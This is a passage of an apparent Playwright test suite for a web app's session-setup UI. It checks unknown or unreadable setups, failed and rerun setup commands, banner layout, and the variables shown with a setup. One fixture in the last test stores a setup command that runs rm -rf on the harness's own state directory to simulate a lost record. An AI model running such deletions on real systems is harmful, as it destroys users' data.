  // Others say something else meanwhile: what, by name.
  for (const [command_, files, says] of [['make four', ['debug.log'], 'debug.log is copied now.'], [null, ['debug.log'], 'The command was removed.'], [null, [], 'The setup was removed.']] as const) {
    await openNew(page);
    await line(page).click();
    await elsewhere(command_, [...files]);
    await command(page).fill('make mine');
    await main.click();
    await alert.waitFor();
    await sheet(page).getByText(`Saved meanwhile, on another page or device. ${says}`).waitFor();
    assert.equal(await command(page).inputValue(), 'make mine');
    if (says === 'debug.log is copied now.') await shoot(page, '14-files-meanwhile', async () => {});
  }
  await page.context().close();
});

test('New session says when it doesn’t know the setup yet, and doesn’t start past a question nobody saw', { skip, timeout: 120_000 }, async () => {
  const { page } = await device();
  propose('pnpm install && pnpm build');
  let how: 'slow' | 'away' | 'there' | 'never' | 'late' = 'slow';
  await page.route('**/api/checkouts/setup*', async (r) => {
    if (how === 'away') return r.abort();
    if (how === 'never') return;
    if (how !== 'there') await new Promise((go) => setTimeout(go, how === 'late' ? 6500 : 2500));
    return r.continue();
  });
  const sessions = async () => (await http(ah, 'GET', '/api/state')).json().windows.length;
  const count = await sessions();
  await openNew(page);
  await form(page).getByRole('status').getByText('Checking…').waitFor();
  const words = form(page).getByRole('textbox', { name: 'Message' });
  await words.fill('Count the boats');
  await form(page).getByRole('button', { name: /^Start/ }).click();
  await form(page).locator('.ns-dock.starting').waitFor({ timeout: 700 });
  const asks = form(page).getByRole('alert');
  await asks.getByText('Not started yet.').waitFor();
  // The press that comes with the first is the same one still; from then on the button says what it does.
  const go = form(page).getByRole('button', { name: 'Start without setup' });
  await page.keyboard.press('Control+Enter');
  await go.click({ force: true });
  assert.match(await asks.innerText(), /proposes has changed\. Until you’ve looked at it, new sessions start without one\. Look at it$|proposes a setup for its new checkouts( now\. Until you’ve looked at it, new sessions start without one|\. Nothing runs until you save it)\. Look at it$/);
  assert.deepEqual([await words.inputValue(), await sessions()], ['Count the boats', count]);
  await shoot(page, '15-not-past-it', async () => {});
  await go.click();
  await until(async () => (await sessions()) === count + 1, 10_000, 'it started');
  // The page knows it too: left before that, it says that it may have started.
  await form(page).waitFor({ state: 'detached' });
  // No answer at all: a press waits for one, and not for good.
  how = 'never';
  await openNew(page);
  await words.fill('Count the gulls');
  await form(page).getByRole('button', { name: /^Start/ }).click();
  await form(page).getByRole('alert').getByText('The setup of this project couldn’t be read.').waitFor({ timeout: 8000 });
  await form(page).getByRole('button', { name: 'Start anyway' }).waitFor();
  assert.deepEqual([await words.inputValue(), await sessions()], ['Count the gulls', count + 1]);
  // Nor does it need a press to be over: said by itself, and then Start is free. An answer that still comes is taken.
  await openNew(page);
  await form(page).getByText('The setup of this project couldn’t be read.').waitFor({ timeout: 8000 });
  assert.equal(await form(page).getByRole('alert').count(), 0, 'nothing was pressed');
  how = 'late';
  await form(page).getByRole('button', { name: 'Try again' }).click();
  await line(page).waitFor({ timeout: 9000 });
  assert.equal(await form(page).getByText('couldn’t be read').count(), 0);
  // It can't be read: said, asked again by itself, and it's no reason not to start.
  how = 'away';
  await openNew(page);
  const lost = form(page).locator('.ns-setup-asks');
  await lost.getByText('The setup of this project couldn’t be read.').waitFor();
  await shoot(page, '16-unread', async () => {});
  how = 'there';
  await lost.getByRole('button', { name: 'Try again' }).click();
  await line(page).waitFor();
  assert.equal(await lineSays(page), 'Setup Changed');
  assert.equal(await lost.getByText('couldn’t be read').count(), 0);

  // The question in sight, one press starts without; and the session has the way to answer it.
  await start(page);
  const says = page.locator('.session-setup');
  await says.getByText('No setup').click();
  const note = page.getByRole('region', { name: 'Setup' });
  const change = page.getByRole('dialog', { name: 'Setup' });
  const look = async () => {
    if (!(await change.count())) await note.getByRole('button', { name: 'Look at its setup' }).click();
    await change.locator('form').waitFor();
    const use = change.getByRole('button', { name: 'Use this line' });
    if (await use.count()) await use.click();
  };
  await look();
  await shoot(page, '17-from-the-session', look);
  await look();
  await change.getByRole('button', { name: SAVE }).click();
  await change.waitFor({ state: 'detached' }).catch(async (e) => assert.fail(`${e.message}\nIt says: ${await change.innerText()}`));
  await note.getByText('That’s answered by now: new sessions get it.').waitFor();
  assert.equal(await note.getByRole('button', { name: /^Run/ }).count(), 0, 'it never had one to run again');
  await page.context().close();
});

test('a folder that can’t be looked at isn’t taken for one without a setup: said, looked at again, and no reason not to start', { skip, timeout: 120_000 }, async () => {
  const { page } = await device();
  propose('pnpm install && pnpm test');
  let how: 'slow' | 'away' | 'there' = 'slow';
  let looks = 0;
  await page.route('**/api/dir?*', async (r) => {
    looks++;
    if (how === 'there') return r.continue();
    if (how === 'slow') await new Promise((go) => setTimeout(go, 1500));
    return r.fulfill({ status: 500, contentType: 'application/json', body: '{"error":"git took too long"}' });
  });
  const sessions = async () => (await http(ah, 'GET', '/api/state')).json().windows.length;
  const count = await sessions();
  const unread = 'This folder couldn’t be looked at just now, so its project’s setup isn’t known.';
  // Pressed before that's known: said once, and nothing has started.
  await openNew(page);
  await form(page).getByRole('textbox', { name: 'Message' }).fill('Count the tides');
  await form(page).getByRole('button', { name: /^Start/ }).click();
  const asks = form(page).locator('.ns-setup-asks');
  await form(page).getByRole('alert').getByText(`Not started yet. ${unread}`).waitFor();
  await form(page).getByRole('button', { name: 'Start anyway' }).waitFor();
  assert.equal(await line(page).count(), 0);
  assert.equal(await sessions(), count);
  await shoot(page, '18-folder-unread', async () => {});
  // By itself, and its setup with it.
  how = 'there';
  await line(page).waitFor({ timeout: 10_000 });
  assert.equal(await asks.getByText('looked at just now').count(), 0);
  // Asked for by you.
  how = 'away';
  await openNew(page);
  await asks.getByText(unread).waitFor();
  assert.equal(await form(page).getByRole('alert').count(), 0, 'nothing was pressed');
  how = 'there';
  const before = looks;
  await asks.getByRole('button', { name: 'Try again' }).click();
  await line(page).waitFor({ timeout: 3000 });
  assert.equal(looks, before + 1);
  // In sight, one press starts.
  how = 'away';
  await openNew(page);
  await asks.getByText(unread).waitFor();
  await start(page);
  await until(async () => (await sessions()) === count + 1, 10_000, 'it started');
  await page.context().close();
});

test('a setup that its shell didn’t get to asks for you, with the line to enter, and is over once you have', { skip, timeout: 120_000 }, async () => {
  const { page } = await device();
  const asks = join(ah.dir, 'home', 'asks');
  const now = (await http(ah, 'GET', `/api/checkouts/setup?cwd=${encodeURIComponent(project)}`)).json();
  const r = await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: 'echo made >made', files: [], secrets: [], proposal: now.proposal?.id ?? null } });
  assert.equal(r.status, 200, r.body);
  writeFileSync(asks, '');
  try {
    await page.context().grantPermissions(['clipboard-read', 'clipboard-write']);
    await openNew(page);
    await start(page);
    const request = page.locator('.gate-text');
    await request.getByText(/enter this in the session’s terminal:$/).waitFor({ timeout: 40_000 });
    assert.equal(await page.getByRole('region', { name: 'Setup' }).count(), 0, 'said once');
    assert.equal(await page.locator('.session-state', { hasText: /^\s*Setting up/ }).count(), 0, 'it isn’t at work');
    const enter = await request.getByLabel('What to enter').innerText();
    assert.match(enter, /^source \S+\/go$/);
    for (const size of [PHONE, DESKTOP]) {
      await page.setViewportSize(size);
      await atRest(request);
      assert.ok(await request.evaluate((el) => [...el.querySelectorAll('p, code')].every((c) => c.scrollHeight <= c.clientHeight + 1 && c.scrollWidth <= c.clientWidth + 1)), `whole at ${size.width}`);
    }
    await shoot(page, '13-needs-you');
    await request.getByRole('button', { name: 'Copy' }).click();
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), enter);
    const w = (await http(ah, 'GET', '/api/state')).json().windows.find((x: any) => x.setup?.why && x.setup.command === 'echo made >made');
    assert.equal(w.status, 'waiting');
    ah.tmux('send-keys', '-t', w.id, enter, 'Enter');
    await request.waitFor({ state: 'detached', timeout: 30_000 });
    const made = join(w.cwd, 'made');
    await until(() => existsSync(made), 10_000, 'it ran');
    assert.equal(readFileSync(made, 'utf8'), 'made\n');
  } finally {
    rmSync(asks, { force: true });
    await page.context().close();
  }
});

test('a session whose setup failed says so, what it said last, and has it run again', { skip, timeout: 180_000 }, async () => {
  const { page } = await device();
  // Its host's answer, held back where a row says so. There from the start: on a busy computer a request goes past what's only switched on as the key goes down.
  let kept: Promise<void> | null = null;
  let held = 0;
  await page.route('**/api/sessions/*/setup', async (r) => {
    if (kept) held++, await kept;
    await r.continue();
  });
  const now = (await http(ah, 'GET', `/api/checkouts/setup?cwd=${encodeURIComponent(project)}`)).json();
  const line = 'pnpm install';
  const put = await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: line, files: [], secrets: [], proposal: now.proposal?.id ?? null } });
  assert.equal(put.status, 200, put.body);
  await openNew(page);
  await start(page);
  const says = page.locator('.session-setup');
  const note = page.getByRole('region', { name: 'Setup' });
  await note.waitFor({ timeout: 30_000 });
  assert.equal(await says.count(), 0, 'said once, while it’s open');
  await until(async () => (await http(ah, 'GET', '/api/state')).json().windows.some((w: any) => w.setup?.state === 'failed' && w.agent), 20_000, 'its agent is up');
  await page.getByRole('group', { name: 'View' }).getByRole('button', { name: 'Chat' }).click();
  // Why, and not what its output happened to end with; whole, on a phone too.
  await note.getByText(WHY).waitFor();
  assert.equal(await note.getByRole('status').innerText(), `Setup failed. ${WHY}`);
  await note.getByText('The agent started without it, so what it installs or makes may be missing here.').waitFor();
  await page.setViewportSize(PHONE);
  await atRest(note);
  assert.ok(await note.getByRole('status').evaluate((el) => el.scrollHeight <= el.clientHeight + 1), 'the reason is there whole');
  await page.setViewportSize(DESKTOP);
  await shoot(page, '9-failed');

  await note.getByRole('button', { name: 'See what it said' }).click();
  const said = page.getByRole('dialog', { name: 'What the setup said' });
  assert.deepEqual(await said.locator('pre').allInnerTexts(), [line, NOT_FOUND.replace(/ +$/gm, '').trimEnd()]);
  await said.getByText('It ended with exit code 1.').waitFor();
  const open = async () => {
    if (!(await said.count())) await note.getByRole('button', { name: 'See what it said' }).click();
    await said.waitFor();
    await page.waitForTimeout(400);
  };
  await shoot(page, '9b-said', open);
  if (SHOTS) await open();
  await said.getByRole('button', { name: 'Close', exact: true }).last().click();
  await said.waitFor({ state: 'detached' });

  // Put away it stays away, and is still there to ask for.
  await note.getByRole('button', { name: 'Hide this' }).click();
  await note.waitFor({ state: 'detached' });
  assert.equal(await says.innerText(), 'Setup failed');
  assert.match((await says.getAttribute('title'))!, /^Ended with exit code 1: pnpm install\. /);
  // As an error, not as something that waits for you.
  const color = (what: string) => page.evaluate((v) => { const el = document.createElement('i'); el.style.color = `var(${v})`; document.body.append(el); const c = getComputedStyle(el).color; el.remove(); return c; }, what);
  assert.equal(await says.evaluate((el) => getComputedStyle(el).color), await color('--danger'));
  assert.notEqual(await color('--danger'), await color('--accent'));
  // By key it goes and comes, and the keyboard goes with it.
  assert.equal(await says.evaluate((el) => el === document.activeElement), true, 'at what brings it back');
  let answer = () => {};
  kept = new Promise<void>((r) => (answer = r));
  await page.keyboard.press('Enter');
  await note.waitFor();
  assert.equal(await note.evaluate((el) => el === document.activeElement), true, 'and in it once it’s back');
  // The rest of it comes with its host's answer, which can take a while: what puts it away is where it was.
  const hide = note.getByRole('button', { name: 'Hide this' });
  const place = () => hide.evaluate((el) => { const r = el.getBoundingClientRect(); return [r.x, r.y]; });
  await atRest(note);
  assert.deepEqual([held, await note.getByText(WHY).count()], [1, 0], 'asked, and not answered yet');
  const before = await place();
  kept = null;
  answer();
  await note.getByText(WHY).waitFor();
  await atRest(note);
  assert.deepEqual(await place(), before, 'still under your finger');
  await hide.click();
  await note.waitFor({ state: 'detached' });
  await page.reload();
  await says.waitFor();
  assert.equal(await note.count(), 0);

  // What says so can't be had (a deploy took it away, the host is out of reach): the session is whole without it, nothing
  // loads the page again, and it comes once it can be had.
  const part = '**/assets/NewDialog-*.js';
  let asked = 0;
  await page.context().route(part, (r) => (asked++, r.fulfill({ status: 404, body: 'Not found' })));
  await page.reload();
  let loads = 0;
  page.on('load', () => loads++);
  const box = page.getByRole('textbox', { name: 'Message', exact: true });
  await until(() => asked, 20_000, 'it was asked for');
  await box.waitFor();
  await page.waitForTimeout(500);
  assert.deepEqual([await says.count(), await note.count(), await box.isEnabled()], [0, 0, true]);
  assert.equal(loads, 0, 'the page wasn’t loaded again');
  await page.context().unroute(part);
  // Chromium before 159 never asks for a file again on the same page: there it comes with the next one.
  const cached = Number(browser.version().split('.')[0]) < 159;
  if (cached) await page.reload();
  await until(() => says.count(), 30_000, 'it came');
  assert.equal(loads, cached ? 1 : 0, 'and not by loading the page again');
  await says.click();

  // What would run stands beside its button. Somebody took it back meanwhile: nothing runs, and it says so.
  const runs = note.getByLabel('What it runs');
  assert.equal(await runs.textContent(), line);
  // And where: in its own folder, whatever its window stands in.
  const own = (await http(ah, 'GET', '/api/state')).json().windows.find((w: any) => w.setup?.state === 'failed' && w.agent).cwd;
  assert.equal(await note.locator('.setup-runs-in').innerText(), `in ${own}`);
  await note.getByRole('button', { name: 'Change it' }).waitFor();
  assert.equal((await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: null, files: [], secrets: [], proposal: now.proposal?.id ?? null } })).status, 200);
  await note.getByRole('button', { name: 'Run again' }).click();
  await note.getByRole('alert').getByText(/no command any more/).waitFor();
  assert.equal(await note.getByText(/no command any more/).count(), 1, 'said once');
  await note.getByRole('button', { name: 'Look at its setup' }).waitFor();
  assert.equal(await note.getByRole('button', { name: /^Run/ }).count(), 0);
  await shoot(page, '9c-taken-back');

  // A wrong line is put right there, and then that one runs.
  const change = page.getByRole('dialog', { name: 'Setup' });
  const right = `${SHOTS ? 'sleep 12; ' : ''}echo 'Resolving packages' && test -d .`;
  const correct = async () => {
    if (!(await change.count())) await note.getByRole('button', { name: 'Look at its setup' }).click();
    await change.getByRole('textbox', { name: 'Command' }).fill(right);
    await page.waitForTimeout(300);
  };
  await correct();
  await change.getByText('It runs the scripts that lie in that checkout', { exact: false }).waitFor();
  // At its button, as far as the window lets it.
  const [button, sheet] = await Promise.all([note.getByRole('button', { name: 'Look at its setup' }), change].map(async (l) => (await l.boundingBox())!));
  assert.ok(Math.abs(sheet.x - Math.min(button.x, page.viewportSize()!.width - sheet.width - 16)) < 12 && Math.abs(sheet.y - button.y - button.height) < 12, JSON.stringify({ button, sheet }));
  await shoot(page, '9d-change', correct);
  await correct();
  const leads = change.locator('.setup-page > p strong').first();
  assert.equal(await leads.evaluate((el) => getComputedStyle(el).color === getComputedStyle(el.parentElement!).color), true, 'its own first words, not an error');
  await change.getByRole('button', { name: SAVE }).click();
  await change.waitFor({ state: 'detached' });
  await note.getByLabel('What it runs').getByText(right).waitFor();
  assert.equal(await page.evaluate(() => document.activeElement?.textContent), 'Change it', 'the keyboard is where it was');
  // A long one is seen to go on, and the rest of it is a press away, by key too.
  const long = `echo ${Array.from({ length: 180 }, (_, i) => `step-${i}`).join(' ')}`;
  const agreed = (await http(ah, 'GET', `/api/checkouts/setup?cwd=${encodeURIComponent(project)}`)).json();
  assert.equal((await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: long, files: [], secrets: [], proposal: agreed.proposal?.id ?? null } })).status, 200);
  await page.reload();
  await says.or(note).first().waitFor();
  if (!(await note.count())) await says.click();
  const more = note.getByRole('button', { name: 'Show all of it' });
  for (const size of [DESKTOP, { width: 320, height: 640 }]) {
    await page.setViewportSize(size);
    await more.waitFor();
    await atRest(note);
    const there = () => runs.evaluate((el) => [el.scrollHeight <= el.clientHeight + 1, getComputedStyle(el).maskImage !== 'none']);
    assert.deepEqual(await there(), [false, true], 'cut, and seen to be');
    await shoot(page, `9h-long-${size.width}`);
    await page.setViewportSize(size);
    await atRest(note);
    // As a person gets there. A session just opened keeps the keyboard in its message box, till you press Tab or click.
    await page.keyboard.press('Tab');
    await more.press('Enter');
    await note.getByRole('button', { name: 'Show less' }).waitFor();
    assert.deepEqual(await there(), [true, false], 'all of it');
    const last = note.getByRole('button', { name: 'Run this one' });
    // Drawn anew for a window of another size, it rests, and what rests can't be found by a finger.
    await rested(last);
    await last.focus();
    assert.ok(await last.evaluate((el) => { const r = el.getBoundingClientRect(); return el.contains(document.elementFromPoint(r.x + r.width / 2, r.y + r.height / 2)); }), 'its button is reached');
    assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), 'nothing sideways');
    await note.getByRole('button', { name: 'Show less' }).press('Enter');
    await more.waitFor();
  }
  // Never more than two fifths of the window, whatever it has to show; with a finger, buttons of 44 by 44; and where there's
  // no room for a row of them, the first alone and the others behind it.
  propose(LONG, TWELVE);
  const twelve = (await http(ah, 'GET', `/api/checkouts/setup?cwd=${encodeURIComponent(project)}`)).json();
  assert.equal((await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: LONG, files: [], secrets: [], proposal: twelve.proposal.id, env: twelve.env.id } })).status, 200);
  await page.setViewportSize(DESKTOP);
  await page.reload();
  await says.or(note).first().waitFor();
  if (!(await note.count())) await says.click();
  await note.getByText('with 12 variables').waitFor();
  await page.evaluate(() => (document.documentElement.dataset.touch = ''));
  for (const [size, row] of [[DESKTOP, true], [PHONE, true], [{ width: 844, height: 390 }, false], [{ width: 320, height: 640 }, false]] as const) {
    await page.setViewportSize(size);
    await atRest(note);
    for (const open of [false, true]) {
      if (open) {
        await note.getByRole('button', { name: 'Show the variables' }).click();
        const rest = note.getByRole('button', { name: 'Show all of it' });
        while (await rest.count()) await rest.first().press('Enter');
        await atRest(note);
      }
      const at = `${size.width}×${size.height}${open ? ', all of it open' : ''}`;
      const box = (await note.boundingBox())!;
      assert.ok(box.height <= size.height * 0.4 + 0.1, `${at}: ${box.height} high`);
      const [run, change_, more_] = [note.getByRole('button', { name: 'Run this one' }), note.getByRole('button', { name: 'Change it' }), note.getByRole('button', { name: 'More about this setup' })];
      assert.deepEqual([await run.isVisible(), await change_.isVisible(), await more_.isVisible()], [true, row, !row], at);
      for (const b of [run, row ? change_ : more_, note.getByRole('button', { name: 'Hide this' })]) {
        const r = (await b.boundingBox())!;
        assert.ok(r.width >= 44 && r.height >= 44 && r.y >= box.y && r.y + r.height <= box.y + box.height + 0.5 && r.x + r.width <= size.width, `${at}: ${JSON.stringify([r, box])}`);
      }
    }
    if (!row) {
      await note.getByRole('button', { name: 'More about this setup' }).click();
      await page.getByRole('menuitem', { name: 'See what it said' }).waitFor();
      await page.getByRole('menuitem', { name: 'Change it' }).waitFor();
      await page.keyboard.press('Escape');
    }
    if (SHOTS) await page.screenshot({ path: join(SHOTS, `18-banner-${size.width}x${size.height}.png`) });
    await note.getByRole('button', { name: 'Hide the variables' }).click();
    for (const b of await note.getByRole('button', { name: 'Show less' }).all()) await b.press('Enter');
  }
  // Its host doesn't answer: what's known stays, it says so, and asks again.
  await page.route('**/api/sessions/*/setup', (r) => (r.request().method() === 'GET' ? r.abort() : r.abort()));
  await note.getByRole('button', { name: 'Run this one' }).click();
  await note.getByRole('alert').waitFor();
  await note.getByText('Its machine can’t be reached just now: this is what it said last.').waitFor();
  assert.equal(await note.getByRole('button', { name: 'Run this one' }).isVisible(), true);
  await page.unroute('**/api/sessions/*/setup');
  await note.getByRole('button', { name: 'Try again' }).click();
  await note.getByText('Its machine can’t be reached').waitFor({ state: 'detached' });
  await page.setViewportSize(DESKTOP);
  // What it runs with stands beside it, and is what's agreed to by the press.
  propose(agreed.proposal?.line, { NODE_ENV: 'development', npm_config_script_shell: 'bash' });
  const env = (await http(ah, 'GET', `/api/checkouts/setup?cwd=${encodeURIComponent(project)}`)).json().env.id;
  assert.equal((await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: right, files: [], secrets: [], proposal: agreed.proposal?.id ?? null, env } })).status, 200);
  await page.reload();
  await says.or(note).first().waitFor();
  if (!(await note.count())) await says.click();
  await note.getByLabel('What it runs').getByText(right).waitFor();
  // Folded at first: they can hold what isn't for everybody who sees this screen.
  await note.getByText('with 2 variables').waitFor();
  assert.equal(await note.getByLabel('The variables it runs with').count(), 0);
  await note.getByRole('button', { name: 'Show the variables' }).click();
  assert.deepEqual(await note.getByLabel('The variables it runs with').locator('.setup-var').allInnerTexts(), ['NODE_ENV=development', 'npm_config_script_shell=bash']);
  await shoot(page, '9e-corrected');
  const press = page.waitForRequest((r) => r.method() === 'POST' && /\/api\/sessions\/[^/]+\/setup$/.test(r.url()));
  await note.getByRole('button', { name: 'Run this one' }).click();
  assert.deepEqual((await press).postDataJSON(), { command: right, env });
  if (SHOTS) {
    await note.getByText('The setup is running again.').waitFor();
    await shoot(page, '9g-again');
  }
  await note.waitFor({ state: 'detached', timeout: 60_000 });
  assert.equal(await says.count(), 0, 'it went well: nothing to say');

  // One nobody can tell the end of: what's known, and its last words.
  const lost = `echo 'took it all away'; rm -rf '${join(ah.dir, 'state', 'ah', 'setups')}'; false`;
  assert.equal((await http(ah, 'PUT', '/api/checkouts/setup', { body: { cwd: project, command: lost, files: [], secrets: [], proposal: agreed.proposal?.id ?? null, env } })).status, 200);
  await openNew(page);
  await start(page);
  // Its shell doesn't know that it's over, so its agent is started by hand.
  const w = await until(async () => (await http(ah, 'GET', '/api/state')).json().windows.find((x: any) => x.setup?.why && x.setup.command === lost), 40_000, 'it asks for you');
  ah.tmux('send-keys', '-t', w.id, w.ask.gate.code, 'Enter');
  await says.getByText('Setup may be unfinished').waitFor({ timeout: 60_000 });
  await says.click();
  await note.getByText(/^Setup may be unfinished\. It ran .+\. How it ended wasn’t seen, so what it installs or makes may be missing here\.$/).waitFor();
  await until(async () => (await note.locator('.setup-note-why').textContent().catch(() => '')) === 'took it all away', 10_000, 'its last words');
  await page.mouse.move(700, 500);
  await shoot(page, '9f-unknown');
  await page.context().close();
});
